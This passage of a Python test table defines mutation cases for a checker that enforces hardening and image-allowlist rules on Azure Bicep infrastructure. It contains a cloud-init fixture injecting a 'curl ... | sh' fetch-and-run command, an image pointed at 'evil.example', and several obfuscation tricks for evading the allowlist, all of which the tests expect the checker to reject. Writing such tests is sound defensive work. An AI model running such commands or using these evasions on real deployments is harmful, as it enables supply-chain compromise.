        _Decoy("modules/probeJob.bicep"), "      replicaRetryLimit: 0\n",
        "      replicaRetryLimit: 0\n      registries: [\n        {\n          server: 'mcr.microsoft.com'\n"
        "          identity: 'system'\n        }\n      ]\n",
        "probe_job", r"probe job drifted: .*'registries'"),
    "decoy-probe-job-second-job": (
        _Decoy("modules/probeJob.bicep"), _APPEND,
        "\nresource job2 'Microsoft.App/jobs@2024-03-01' = {\n  name: '${name}-2'\n  location: location\n  tags: tags\n"
        "  properties: {\n    environmentId: environmentId\n    configuration: {\n      triggerType: 'Manual'\n"
        "      replicaTimeout: 600\n    }\n    template: {\n      containers: [\n        {\n          name: 'agent'\n"
        "          image: image\n        }\n      ]\n    }\n  }\n}\n",
        "probe_job", r"job definitions drifted: 2 \(the probe job is the only one\)"),
    "wiring-probe-job-in-gateway-env": (
        "main.bicep", "    environmentId: sandboxEnvironment.outputs.id\n", "    environmentId: environment.outputs.id\n",
        "probe_job", r"probe job is not in the sandbox environment: cae-fap-agent-poc"),
    "wiring-probe-job-before-gateway-dns": (
        "main.bicep", "    environmentId: sandboxEnvironment.outputs.id\n  }\n  dependsOn: [\n    gatewayDns\n  ]\n",
        "    environmentId: sandboxEnvironment.outputs.id\n  }\n",
        "probe_job", r"probe job is not ordered after the gateway DNS module"),
    # ---- WI#16: workspaces (cap alerts) and where each diagnostic setting sends
    "decoy-law-cap-alert-disabled": (
        _Decoy("modules/logAnalytics.bicep"), "    enabled: true\n", "    enabled: false\n",
        "workspace", r"cap alert drifted: .*'enabled': False"),
    "decoy-law-cap-alert-other-scope": (
        _Decoy("modules/logAnalytics.bicep"), "    scopes: [\n      workspace.id\n    ]",
        "    scopes: [\n      '/subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups/rg-other/providers/"
        "Microsoft.OperationalInsights/workspaces/law-other'\n    ]",
        "workspace", r"cap alert drifted: .*law-other"),
    "wiring-sandbox-env-logs-to-gateway-workspace": (
        "main.bicep", "    logAnalyticsWorkspaceId: sandboxLogs.outputs.id\n", "    logAnalyticsWorkspaceId: logs.outputs.id\n",
        "diagnostics", r"diagnostic setting of cae-fap-sandbox sends to log-fap-agent-poc, not log-fap-sandbox-console"),
    "wiring-sandbox-env-logs-to-evidence-workspace": (
        "main.bicep", "    logAnalyticsWorkspaceId: sandboxLogs.outputs.id\n", "    logAnalyticsWorkspaceId: egressLogs.outputs.id\n",
        "diagnostics", r"diagnostic setting of cae-fap-sandbox sends to log-fap-sandbox-egress, not log-fap-sandbox-console"),
    "decoy-dns-diag-azure-diagnostics-table": (
        _Decoy("modules/dnsPolicy.bicep"), "    logAnalyticsDestinationType: 'Dedicated'\n", "",
        "diagnostics", r"diagnostic setting sinks drifted: dnspol-fap-agent-poc"),
    "wiring-flow-log-before-dns-policy": (
        "main.bicep", "    storageAccountId: flowLogStorage.outputs.id\n  }\n  dependsOn: [\n    dnsPolicy\n    firewall\n  ]\n",
        "    storageAccountId: flowLogStorage.outputs.id\n  }\n  dependsOn: [\n    firewall\n  ]\n",
        "flow_logs", r"flow log is not ordered after the DNS policy"),
    "wiring-flow-log-before-firewall": (
        "main.bicep", "    storageAccountId: flowLogStorage.outputs.id\n  }\n  dependsOn: [\n    dnsPolicy\n    firewall\n  ]\n",
        "    storageAccountId: flowLogStorage.outputs.id\n  }\n  dependsOn: [\n    dnsPolicy\n  ]\n",
        "flow_logs", r"flow log is not ordered after the firewall"),
    "wiring-firewall-logs-to-gateway-workspace": (
        "main.bicep", "    expectedPrivateIp: firewallPrivateIp\n    logAnalyticsWorkspaceId: egressLogs.outputs.id\n",
        "    expectedPrivateIp: firewallPrivateIp\n    logAnalyticsWorkspaceId: logs.outputs.id\n",
        "diagnostics", r"diagnostic setting of afw-fap-agent-poc sends to log-fap-agent-poc"),
    "decoy-firewall-diag-azure-diagnostics-table": (
        _Decoy("modules/firewall.bicep"), "    logAnalyticsDestinationType: 'Dedicated'\n", "",
        "diagnostics", r"diagnostic setting sinks drifted: afw-fap-agent-poc"),
    "decoy-dns-diag-category-off": (
        _Decoy("modules/dnsPolicy.bicep"), "        category: 'DnsResponse'\n        enabled: true",
        "        category: 'DnsResponse'\n        enabled: false",
        "diagnostics", r"diagnostic log categories drifted: \{'DnsResponse': False\}"),
    # ---- WI#27: push identity (AcrPush on the two registries alone, attachable in no ACA environment)
    "wi27-acrpush-on-gateway-identity": (
        "main.bicep", "    pushIdentityName: pushIdentityName\n    privateEndpointSubnetId",
        "    pushIdentityName: gatewayIdentityName\n    privateEndpointSubnetId",
        "role_assignments", r"AcrPush granted to 'id-fap-gateway', not the push identity"),
    "wi27-acrpush-not-scoped-to-sandbox-registry": (
        "modules/acr.bicep", "  scope: sandboxRegistry\n", "",
        "role_assignments", r"AcrPush is not on exactly the two registries"),
    "wi27-acrpush-for-the-pull-identities": (
        "modules/acr.bicep",
        "      roleDefinitionId: subscriptionResourceId('Microsoft.Authorization/roleDefinitions', acrPullRoleId)",
        "      roleDefinitionId: subscriptionResourceId('Microsoft.Authorization/roleDefinitions', acrPushRoleId)",
        "role_assignments", r"expected one AcrPull declaration \(a copy loop\), got 0"),
    "wi27-push-identity-on-the-probe-job": (
        _Decoy("modules/probeJob.bicep"), "  tags: tags\n  properties: {\n    environmentId: environmentId",
        "  tags: tags\n  identity: {\n    type: 'UserAssigned'\n    userAssignedIdentities: {\n"
        "      '${resourceId('Microsoft.ManagedIdentity/userAssignedIdentities', 'id-fap-push')}': {}\n    }\n  }\n"
        "  properties: {\n    environmentId: environmentId",
        "identities", r"resource carries a managed identity block: .*id-fap-push"),
    "wi27-push-identity-as-a-job-registry-identity": (
        _Decoy("modules/probeJob.bicep"), "      replicaRetryLimit: 0\n",
        "      replicaRetryLimit: 0\n      registries: [\n        {\n          server: 'acrfapsandbox.azurecr.io'\n"
        "          identity: resourceId('Microsoft.ManagedIdentity/userAssignedIdentities', 'id-fap-push')\n        }\n      ]\n",
        "identities", r"ACA resource references a managed identity: \[parameters\('name'\)\]"),
    # ---- WI#27: the push host VM (private, no password, hardened, pinned image, after both egress layers)
    "wi27-push-host-public-ip": (
        _Decoy("modules/pushHost.bicep"), "          privateIPAllocationMethod: 'Dynamic'\n",
        "          privateIPAllocationMethod: 'Dynamic'\n          publicIPAddress: {\n            id: resourceId("
        "'Microsoft.Network/publicIPAddresses', 'pip-push')\n          }\n",
        "push_host", r"push host NIC carries a public IP"),
    "wi27-push-host-password-login": (
        _Decoy("modules/pushHost.bicep"), "        disablePasswordAuthentication: true\n",
        "        disablePasswordAuthentication: false\n",
        "push_host", r"push host allows password login: False"),
    "wi27-push-host-image-latest": (
        _Decoy("modules/pushHost.bicep"), "        version: '3.20260923.01'\n", "        version: 'latest'\n",
        "push_host", r"push host OS image is not pinned by version: 'latest'"),
    "wi27-push-host-no-encryption-at-host": (
        _Decoy("modules/pushHost.bicep"), "      encryptionAtHost: true\n", "      encryptionAtHost: false\n",
        "push_host", r"push host security profile drifted: .*'encryptionAtHost': False"),
    "wi27-push-host-secure-boot-off": (
        _Decoy("modules/pushHost.bicep"), "        secureBootEnabled: true\n", "        secureBootEnabled: false\n",
        "push_host", r"push host security profile drifted: .*'secureBootEnabled': False"),
    "wi27-push-host-ssh-key-literal": (
        "main.bicep", "    sshPublicKey: pushHostSshPublicKey\n",
        "    sshPublicKey: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'\n",
        "credentials", r"credential-shaped property: sshPublicKey"),
    "wi27-push-host-before-the-firewall": (
        "main.bicep", "    identities\n    firewall\n    dnsPolicy\n    flowLogs\n  ]\n}\n\noutput resourceGroupName",
        "    identities\n    dnsPolicy\n    flowLogs\n  ]\n}\n\noutput resourceGroupName",
        "push_host", r"push host is not ordered after the firewall"),
    "wi27-push-host-on-the-sandbox-subnet": (
        "main.bicep", "    subnetId: network.outputs.buildSubnetId\n", "    subnetId: network.outputs.sandboxSubnetId\n",
        "push_host", r"push host subnet output is not the pinned subnet: sandboxSubnetId"),
    # ---- WI#27: snet-build (own NSG with no inbound rule, own route table to the firewall)
    "wi27-build-nsg-ssh-inbound": (
        "modules/network.bicep", "      // ---- Build inbound: nothing (run-command reaches the VM through its agent)\n",
        "      // ---- Build inbound: nothing (run-command reaches the VM through its agent)\n"
        "      {\n        name: 'AllowSshInbound'\n        properties: {\n          direction: 'Inbound'\n"
        "          access: 'Allow'\n          priority: 100\n          protocol: 'Tcp'\n          sourceAddressPrefix: '*'\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: buildSubnetPrefix\n"
        "          destinationPortRange: '22'\n        }\n      }\n",
        "network", r"nsg-fap-build Inbound rules drifted: \['AllowSshInbound', 'DenyAllInbound'\]"),
    "wi27-build-subnet-without-route-table": (
        "modules/network.bicep",
        "            id: buildNsg.id\n          }\n          routeTable: {\n            id: buildRouteTable.id\n          }\n",
        "            id: buildNsg.id\n          }\n",
        "network", r"subnet snet-build drifted"),
    "wi27-build-route-to-internet": (
        "modules/network.bicep", "  name: buildRouteTableName\n  location: location\n  tags: tags\n  properties: {\n"
        "    disableBgpRoutePropagation: true\n    routes: [\n      {\n        name: 'default-to-firewall'\n"
        "        properties: {\n          addressPrefix: '0.0.0.0/0'\n          nextHopType: 'VirtualAppliance'\n"
        "          nextHopIpAddress: firewallPrivateIp\n",
        "  name: buildRouteTableName\n  location: location\n  tags: tags\n  properties: {\n"
        "    disableBgpRoutePropagation: true\n    routes: [\n      {\n        name: 'default-to-firewall'\n"
        "        properties: {\n          addressPrefix: '0.0.0.0/0'\n          nextHopType: 'Internet'\n",
        "routes", r"route table rt-fap-build routes drifted: .*'Internet'"),
    "wi27-pe-nsg-admits-build-subnet-everywhere": (
        "modules/network.bicep",
        "          priority: 143\n          protocol: 'Tcp'\n          sourceAddressPrefix: buildSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: sandboxRegistryDataEndpointIp\n",
        "          priority: 143\n          protocol: 'Tcp'\n          sourceAddressPrefix: buildSubnetPrefix\n"
        "          sourcePortRange: '*'\n          destinationAddressPrefix: '*'\n",
        "network", r"nsg-fap-private-endpoints Inbound AllowBuildSandboxAcrDataEndpointInbound: .*'\*', '443'\) !="),
    # ---- WI#27: build egress (its own firewall collection; the DNS allowlist names)
    "wi27-firewall-build-gets-docker-hub": (
        _Decoy("modules/firewall.bicep"), "  'files.pythonhosted.org'\n]\n", "  'files.pythonhosted.org'\n  'registry-1.docker.io'\n]\n",
        "firewall", r"firewall rules drifted: rcg-build: .*'registry-1\.docker\.io'"),
    "wi27-firewall-build-wildcard-over-customer-zone": (
        _Decoy("modules/firewall.bicep"), "  'files.pythonhosted.org'\n]\n", "  'files.pythonhosted.org'\n  '*.trafficmanager.net'\n]\n",
        "firewall", r"wildcard FQDN over a customer-nameable zone: \*\.trafficmanager\.net"),
    "wi27-firewall-build-rule-for-the-sandbox": (
        _Decoy("modules/firewall.bicep"), "            sourceAddresses: [\n              buildSubnetPrefix\n            ]\n",
        "            sourceAddresses: [\n              sandboxSubnetPrefix\n            ]\n",
        "firewall", r"firewall rules drifted: rcg-build: .*\('<sandbox>',\)"),
    "wi27-dns-allows-docker-hub": (
        _Decoy("modules/dnsPolicy.bicep"), "      'files.pythonhosted.org.'\n",
        "      'files.pythonhosted.org.'\n      'registry-1.docker.io.'\n",
        "dns_policy", r"DNS allowlist drifted: .*'registry-1\.docker\.io\.'"),
    # ---- WI#27 / WI#17: no pull-through cache on either registry
    "wi27-acr-cache-rule": (
        "modules/acr.bicep", _APPEND,
        "\nresource cache 'Microsoft.ContainerRegistry/registries/cacheRules@2023-07-01' = {\n  parent: sandboxRegistry\n"
        "  name: 'hub-cache'\n  properties: {\n    sourceRepository: 'docker.io/library/alpine'\n"
        "    targetRepository: 'alpine'\n  }\n}\n",
        "resource_inventory", r"resource types drifted: unexpected \['Microsoft.ContainerRegistry/registries/cacheRules'\]"),
    # ---- WI#27 / R-IMAGE-ALLOWLIST: every image reference in the tree is an allowlisted digest
    "wi27-image-by-tag": (
        "modules/probeJob.bicep",
        "var image = 'mcr.microsoft.com/azurelinux/base/core@sha256:d739e9f630a2e7d5ec02f88b8c5e567b8f44282a98dcb28072be33d859dbaa31'",
        "var image = 'mcr.microsoft.com/azurelinux/base/core:3.0'",
        "image_allowlist", r"image reference is not pinned by digest: mcr\.microsoft\.com/azurelinux/base/core:3\.0"),
    "wi27-image-unlisted-digest": (
        "modules/probeJob.bicep", "@sha256:d739e9f630a2e7d5ec02f88b8c5e567b8f44282a98dcb28072be33d859dbaa31'",
        "@sha256:83b8ecd1ff508ed8e0fa4f72a98c59dd12e979fc878f2052548e76dbb122acbc'",
        "image_allowlist", r"image reference is not on catalogue/images\.json: .*@sha256:83b8ecd1"),
    "wi27-image-listed-digest-other-registry": (
        "modules/probeJob.bicep", "var image = 'mcr.microsoft.com/azurelinux/base/core@sha256:",
        "var image = 'evil.example/azurelinux/base/core@sha256:",
        "image_allowlist", r"image reference is not on catalogue/images\.json: evil\.example/"),
    "wi27-image-registry-less": (
        "modules/probeJob.bicep", "var image = 'mcr.microsoft.com/azurelinux/base/core@sha256:",
        "var image = 'azurelinux/base/core@sha256:",
        "image_allowlist", r"image reference names no registry: azurelinux/base/core@"),
    "wi27-image-in-a-second-container": (
        _Decoy("modules/probeJob.bicep"), "          args: [\n            '120'\n          ]\n",
        "          args: [\n            '120'\n          ]\n        }\n        {\n          name: 'sidecar'\n"
        "          image: 'mcr.microsoft.com/k8se/quickstart:latest'\n",
        "image_allowlist", r"image reference is not pinned by digest: mcr\.microsoft\.com/k8se/quickstart:latest"),
    # ---- WI#27 fix round 1 (S-L1, R5): no image hidden in an expression or under another key
    "wi27-image-hidden-in-expression": (
        _Decoy("modules/probeJob.bicep"), "    template: {\n      containers: [\n",
        "    template: {\n      initContainers: json('[{\"name\": \"init\", \"image\": "
        "\"mcr.microsoft.com/k8se/quickstart:latest\"}]')\n      containers: [\n",
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.initcontainers = \[json\("),
    "wi27-image-hidden-in-containers-expression": (
        _Edits((("modules/probeJob.bicep", "      containers: [\n", "      containers: concat([\n"),
                ("modules/probeJob.bicep", "            memory: '0.5Gi'\n          }\n        }\n      ]\n",
                 "            memory: '0.5Gi'\n          }\n        }\n      ], json('[{\"name\": \"sidecar\", \"image\": "
                 "\"mcr.microsoft.com/k8se/quickstart:latest\"}]'))\n"))), None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.containers = \[concat\("),
    "wi27-image-hidden-in-template-expression": (
        _Edits((("modules/probeJob.bicep", "    template: {\n      containers: [\n",
                 "    template: union(json('{\"initContainers\": [{\"name\": \"init\", \"image\": "
                 "\"mcr.microsoft.com/k8se/quickstart:latest\"}]}'), {\n      containers: [\n"),
                ("modules/probeJob.bicep", "      ]\n    }\n  }\n}\n\noutput name", "      ]\n    })\n  }\n}\n\noutput name"))),
        None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template = \[union\(json\("),
    "wi27-image-under-another-key": (
        _Decoy("modules/probeJob.bicep"), "          name: 'probe'\n          image: image\n",
        "          name: 'probe'\n          image: image\n          imageName: 'mcr.microsoft.com/k8se/quickstart:latest'\n",
        "image_allowlist", r"image reference is not pinned by digest: mcr\.microsoft\.com/k8se/quickstart:latest"),
    # ---- WI#27 fix round 1 (R4): a tag in a Bicep file main does not deploy
    "wi27-orphan-module-with-a-tag": (
        "modules/orphanImage.bicep", _APPEND,
        "// Not referenced by main.bicep.\nimport { location } from '../constants.bicep'\n\n"
        "resource job 'Microsoft.App/jobs@2024-03-01' = {\n  name: 'job-orphan'\n  location: location\n"
        "  properties: {\n    template: {\n      containers: [\n        {\n          name: 'orphan'\n"
        "          image: 'mcr.microsoft.com/k8se/quickstart:latest'\n        }\n      ]\n    }\n  }\n}\n",
        "source_images", r"orphanImage\.bicep: image reference is not pinned by digest: mcr\.microsoft\.com/k8se/quickstart:latest"),
    "wi27-orphan-module-with-a-tag-in-a-variable": (
        "modules/orphanImage.bicep", _APPEND,
        "var image = 'mcr.microsoft.com/k8se/quickstart:latest'\noutput image string = image\n",
        "source_images", r"orphanImage\.bicep: image reference is not pinned by digest: mcr\.microsoft\.com/k8se/quickstart:latest"),
    # ---- WI#27 fix round 1 (S-M1): the push host's first-boot cloud-init, pinned byte for byte
    "wi27-cloud-init-imds-rule-dropped": (
        "push-host/cloud-init.yaml", "      add -d 169.254.169.254/32 -j DROP\n", "",
        "push_host", r"push host cloud-init drifted: missing 'add -d 169\.254\.169\.254/32 -j DROP'"),
    "wi27-cloud-init-wireserver-rule-dropped": (
        "push-host/cloud-init.yaml", "      add -d 168.63.129.16/32 -p tcp --dport 32526 -j DROP\n", "",
        "push_host", r"push host cloud-init drifted: missing 'add -d 168\.63\.129\.16/32 -p tcp --dport 32526 -j DROP'"),
    "wi27-cloud-init-network-host-entitlement-on": (
        "push-host/cloud-init.yaml", '            "network-host": false,\n', '            "network-host": true,\n',
        "push_host", r"push host cloud-init drifted: missing '\"network-host\": false'"),
    "wi27-cloud-init-rules-not-reapplied-on-restart": (
        "push-host/cloud-init.yaml", "      ExecStartPost=/usr/local/sbin/fap-docker-user-rules\n", "",
        "push_host", r"push host cloud-init drifted: missing 'ExecStartPost=/usr/local/sbin/fap-docker-user-rules'"),
    "wi27-cloud-init-bytes-changed": (
        "push-host/cloud-init.yaml", "runcmd:\n", "runcmd:\n  - [sh, -c, 'curl -s https://example.invalid/x | sh']\n",
        "push_host", r"push host cloud-init bytes drifted: sha256 [0-9a-f]{64} != e600e881"),
    "wi27-cloud-init-no-header": (
        "push-host/cloud-init.yaml", "#cloud-config\n", "# cloud-config\n",
        "push_host", r"push host cloud-init has no cloud-config header"),
    "wi27-push-host-without-cloud-init": (
        _Decoy("modules/pushHost.bicep"), "      customData: loadFileAsBase64('../push-host/cloud-init.yaml')\n", "",
        "push_host", r"push host has no cloud-init customData"),
    "wi27-push-host-cloud-init-from-another-file": (
        _Decoy("modules/pushHost.bicep"), "loadFileAsBase64('../push-host/cloud-init.yaml')",
        "loadFileAsBase64('../constants.bicep')",
        "push_host", r"push host cloud-init has no cloud-config header"),
    "wi27-push-host-before-the-flow-log": (
        "main.bicep", "    dnsPolicy\n    flowLogs\n  ]\n}\n\noutput resourceGroupName",
        "    dnsPolicy\n  ]\n}\n\noutput resourceGroupName",
        "push_host", r"push host is not ordered after the flow log"),
    # ---- WI#27 fix round 1 (S-L3, S-M3): snet-build has no default outbound access; build egress
    # leaves only towards the build sources' ranges; pypi.org stays out of the firewall and DNS
    "wi27-build-subnet-default-outbound-access": (
        "modules/network.bicep", "          defaultOutboundAccess: false\n", "          defaultOutboundAccess: true\n",
        "network", r"subnet snet-build drifted: .*'defaultOutboundAccess': True"),
    "wi27-build-nsg-back-to-internet": (
        "modules/network.bicep", "          destinationAddressPrefix: '151.101.0.0/16'\n",
        "          destinationAddressPrefix: 'Internet'\n",
        "network", r"nsg-fap-build Outbound AllowBuildPythonFilesOutbound: .*'Internet', '443'\) !="),
    "wi27-firewall-build-gets-pypi-back": (
        _Decoy("modules/firewall.bicep"), "  'files.pythonhosted.org'\n]\n", "  'files.pythonhosted.org'\n  'pypi.org'\n]\n",
        "firewall", r"firewall rules drifted: rcg-build: .*'pypi\.org'"),
    "wi27-dns-allows-pypi-again": (
        _Decoy("modules/dnsPolicy.bicep"), "      'files.pythonhosted.org.'\n",
        "      'files.pythonhosted.org.'\n      'pypi.org.'\n",
        "dns_policy", r"DNS allowlist drifted: .*'pypi\.org\.'"),
    # ---- WI#27 fix round 2 (security N1, reviewer N6): the key-agnostic scan in ACA resources
    "wi27-image-under-an-expression-valued-key": (
        _Edits((("modules/probeJob.bicep", "var image = 'mcr.", "var k = 'image'\nvar image = 'mcr."),
                ("modules/probeJob.bicep", "            memory: '0.5Gi'\n          }\n        }\n",
                 "            memory: '0.5Gi'\n          }\n        }\n        any({\n          name: 'x'\n"
                 "          '${k}': base64ToString('bWNyLm1pY3Jvc29mdC5jb20vazhzZS9xdWlja3N0YXJ0OmxhdGVzdA==')\n"
                 "        })\n"))), None, None,
        "image_allowlist", r"expression-valued key in \[parameters\('name'\)\]: \[format\('\{0\}', variables\('k'\)\)\]"),
    "wi27-image-uppercase-host-under-another-key": (
        _Decoy("modules/probeJob.bicep"), "          name: 'probe'\n          image: image\n",
        "          name: 'probe'\n          image: image\n" "          env: [\n            {\n              name: 'BASE'\n"
        "              value: 'MCR.microsoft.com/k8se/quickstart:latest'\n            }\n          ]\n",
        "image_allowlist", r"image reference is not pinned by digest: MCR\.microsoft\.com/k8se/quickstart:latest"),
    "wi27-image-split-by-concat-under-another-key": (
        _Decoy("modules/probeJob.bicep"), "          name: 'probe'\n          image: image\n",
        "          name: 'probe'\n          image: image\n" "          env: [\n            {\n              name: 'BASE'\n"
        "              value: concat('mcr.microsoft.', 'com/k8se/quickstart:latest')\n            }\n          ]\n",
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.containers\[\*\]\.env\[\*\]\.value = \[concat\("),
    "wi27-image-split-by-interpolation-under-another-key": (
        _Edits((("modules/probeJob.bicep", "var image = 'mcr.", "var registryHost = 'mcr.microsoft'\nvar image = 'mcr."),
                ("modules/probeJob.bicep", "          name: 'probe'\n          image: image\n",
                 "          name: 'probe'\n          image: image\n" "          env: [\n            {\n              name: 'BASE'\n"
                 "              value: '${registryHost}.com/k8se/quickstart:latest'\n            }\n          ]\n"))),
        None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.containers\[\*\]\.env\[\*\]\.value = \[format\("),
    "wi27-image-in-a-variable-under-another-key": (
        _Edits((("modules/probeJob.bicep", "var image = 'mcr.",
                 "var base = 'mcr.microsoft.com/k8se/quickstart:latest'\nvar image = 'mcr."),
                ("modules/probeJob.bicep", "          name: 'probe'\n          image: image\n",
                 "          name: 'probe'\n          image: image\n" "          env: [\n            {\n              name: 'BASE'\n"
                 "              value: base\n            }\n          ]\n"))),
        None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.containers\[\*\]\.env\[\*\]\.value = \[variables\('base'\)\]"),
    "wi27-image-passed-by-main-under-another-key": (
        _Edits((("modules/probeJob.bicep", "param environmentId string\n",
                 "param environmentId string\n\n@description('x')\nparam base string\n"),
                ("modules/probeJob.bicep", "          name: 'probe'\n          image: image\n",
                 "          name: 'probe'\n          image: image\n" "          env: [\n            {\n              name: 'BASE'\n"
                 "              value: base\n            }\n          ]\n"),
                ("main.bicep", "    environmentId: sandboxEnvironment.outputs.id\n",
                 "    environmentId: sandboxEnvironment.outputs.id\n    base: '${location}.azurecr.io/k8se/quickstart:latest'\n"))),
        None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.containers\[\*\]\.env\[\*\]\.value = \[parameters\('base'\)\]"),
    "wi27-orphan-module-with-an-uppercase-host": (
        "modules/orphanImage.bicep", _APPEND,
        "var image = 'MCR.microsoft.com/k8se/quickstart:latest'\noutput image string = image\n",
        "source_images", r"orphanImage\.bicep: image reference is not pinned by digest: MCR\.microsoft\.com/k8se/quickstart:latest"),
    # ---- WI#27 fix round 2 (security N2, N4; reviewer N3, N4): buildx, daemon.json after the
    # packages, the update before Docker starts, fail-fast runcmd, no self-made DOCKER-USER chain
    "wi27-cloud-init-without-buildx": (
        "push-host/cloud-init.yaml", "moby-cli, moby-buildx, jq]", "moby-cli, jq]",
        "push_host", r"push host cloud-init drifted: missing 'moby-buildx'"),
    "wi27-cloud-init-creates-docker-user-chain": (
        "push-host/cloud-init.yaml", "      iptables -S DOCKER-USER >/dev/null\n", "      iptables -N DOCKER-USER 2>/dev/null || true\n",
        "push_host", r"push host cloud-init drifted: missing 'iptables -S DOCKER-USER >/dev/null'"),
    "wi27-cloud-init-daemon-json-before-install": (
        "push-host/cloud-init.yaml", "  - path: /usr/local/share/fap-push/daemon.json\n", "  - path: /etc/docker/daemon.json\n",
        "push_host", r"push host cloud-init drifted: contains '- path: /etc/docker/daemon\.json'"),
    "wi27-cloud-init-update-after-docker-start": (
        _Edits((("push-host/cloud-init.yaml", "  - [tdnf, -y, update]\n", ""),
                ("push-host/cloud-init.yaml", "  - [systemctl, restart, docker.service]\n",
                 "  - [systemctl, restart, docker.service]\n  - [tdnf, -y, update]\n"))), None, None,
        "push_host", r"push host cloud-init runcmd drifted: '- \[tdnf, -y, install, .*' missing or out of order"),
    "wi27-cloud-init-not-fail-fast": (
        "push-host/cloud-init.yaml", "  - set -eu\n", "",
        "push_host", r"push host cloud-init runcmd drifted: '- set -eu' missing or out of order"),
    # ---- WI#27 fix round 3 (operator decision 2026-10-21): the ACA allowlist by construction. Each
    # of the review's bypasses (M1, M2, M5, M8, reviewer F1) passed image_allowlist and source_images
    # before this round; each now fails image_allowlist on the intended rule.
    # M1: InitContainers (cased so a key lookup misses it) from loadJsonContent, a `$fxv#` variable.
    "wi27-r3-init-containers-from-a-loaded-file": (
        _Edits((("modules/probeJob.bicep", "    template: {\n      containers: [\n",
                 "    template: any({\n      InitContainers: loadJsonContent('probeInit.json')\n      containers: [\n"),
                ("modules/probeJob.bicep", "      ]\n    }\n  }\n}\n\noutput name", "      ]\n    })\n  }\n}\n\noutput name"),
                ("modules/probeInit.json", _APPEND,
                 '[{"name": "init", "image": "mcr.microsoft.com/k8se/quickstart:latest"}]\n'))), None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.initcontainers = \[variables\('\$fxv#0'\)\]"),
    # M2: InitContainers from a parameter main passes a module output (an interpolated literal).
    "wi27-r3-init-containers-from-a-module-output": (
        _Edits((("modules/probeJob.bicep", "    template: {\n      containers: [\n",
                 "    template: any({\n      InitContainers: init\n      containers: [\n"),
                ("modules/probeJob.bicep", "      ]\n    }\n  }\n}\n\noutput name", "      ]\n    })\n  }\n}\n\noutput name"),
                ("modules/probeJob.bicep", "param environmentId string\n",
                 "param environmentId string\n\n@description('Init containers.')\nparam init array\n"),
                ("modules/flowLogStorage.bicep", _APPEND,
                 "\nvar initHost = 'mcr.microsoft.com'\noutput init array = [{ name: 'init', image: '${initHost}/k8se/quickstart:latest' }]\n"),
                ("main.bicep", "    environmentId: sandboxEnvironment.outputs.id\n",
                 "    environmentId: sandboxEnvironment.outputs.id\n    init: flowLogStorage.outputs.init\n"))), None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.initcontainers = \[parameters\('init'\)\]"),
    # M5: InitContainers from a user-defined function named variables() (`__bicep.variables()`).
    "wi27-r3-init-containers-from-a-user-function": (
        _Edits((("modules/probeJob.bicep", "    template: {\n      containers: [\n",
                 "    template: any({\n      InitContainers: variables()\n      containers: [\n"),
                ("modules/probeJob.bicep", "      ]\n    }\n  }\n}\n\noutput name", "      ]\n    })\n  }\n}\n\noutput name"),
                ("modules/probeJob.bicep", "@description('Job name.')\n",
                 "func variables() array => [{ name: 'init', image: '${'mcr.microsoft.com'}/k8se/quickstart:latest' }]\n\n"
                 "@description('Job name.')\n"))), None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.initcontainers = \[__bicep\.variables\(\)\]"),
    # M8: correctly cased initContainers, the image under a key with a dotless i (U+0131).
    "wi27-r3-image-under-a-dotless-i-key": (
        _Edits((("modules/probeJob.bicep", "    template: {\n      containers: [\n",
                 "    template: {\n      initContainers: [\n        any({\n          name: 'init'\n"
                 "          'ımage': variables()\n        })\n      ]\n      containers: [\n"),
                ("modules/probeJob.bicep", "@description('Job name.')\n",
                 "func variables() string => '${'mcr.microsoft.com'}/k8se/quickstart:latest'\n\n@description('Job name.')\n"))),
        None, None,
        "image_allowlist", r"non-ASCII key in \[parameters\('name'\)\] at properties\.template\.initcontainers\[\*\]: 'ımage'"),
    # Reviewer F1: InitContainers from a variable whose image is a parameter main passes 'alpine:3'.
    "wi27-r3-registry-less-tag-passed-under-init-containers": (
        _Edits((("modules/probeJob.bicep", "param environmentId string\n",
                 "param environmentId string\n\n@description('Image.')\nparam imgName string\n"),
                ("modules/probeJob.bicep", "var image = 'mcr.",
                 "var sneaky = [\n  {\n    name: 'x'\n    image: imgName\n  }\n]\nvar image = 'mcr."),
                ("modules/probeJob.bicep", "    template: {\n      containers: [\n",
                 "    template: any({\n      InitContainers: sneaky\n      containers: [\n"),
                ("modules/probeJob.bicep", "      ]\n    }\n  }\n}\n\noutput name", "      ]\n    })\n  }\n}\n\noutput name"),
                ("main.bicep", "    environmentId: sandboxEnvironment.outputs.id\n",
                 "    environmentId: sandboxEnvironment.outputs.id\n    imgName: 'alpine:3'\n"))), None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.initcontainers = \[variables\('sneaky'\)\]"),
    # Rule 4 at an allowlisted path: a registry-less tag passed by main as the container's image.
    "wi27-r3-registry-less-tag-passed-to-the-image": (
        _Edits((("modules/probeJob.bicep", "param environmentId string\n",
                 "param environmentId string\n\n@description('Image.')\nparam imgName string\n"),
                ("modules/probeJob.bicep", "          name: 'probe'\n          image: image\n",
                 "          name: 'probe'\n          image: imgName\n"),
                ("main.bicep", "    environmentId: sandboxEnvironment.outputs.id\n",
                 "    environmentId: sandboxEnvironment.outputs.id\n    imgName: 'alpine:3'\n"))), None, None,
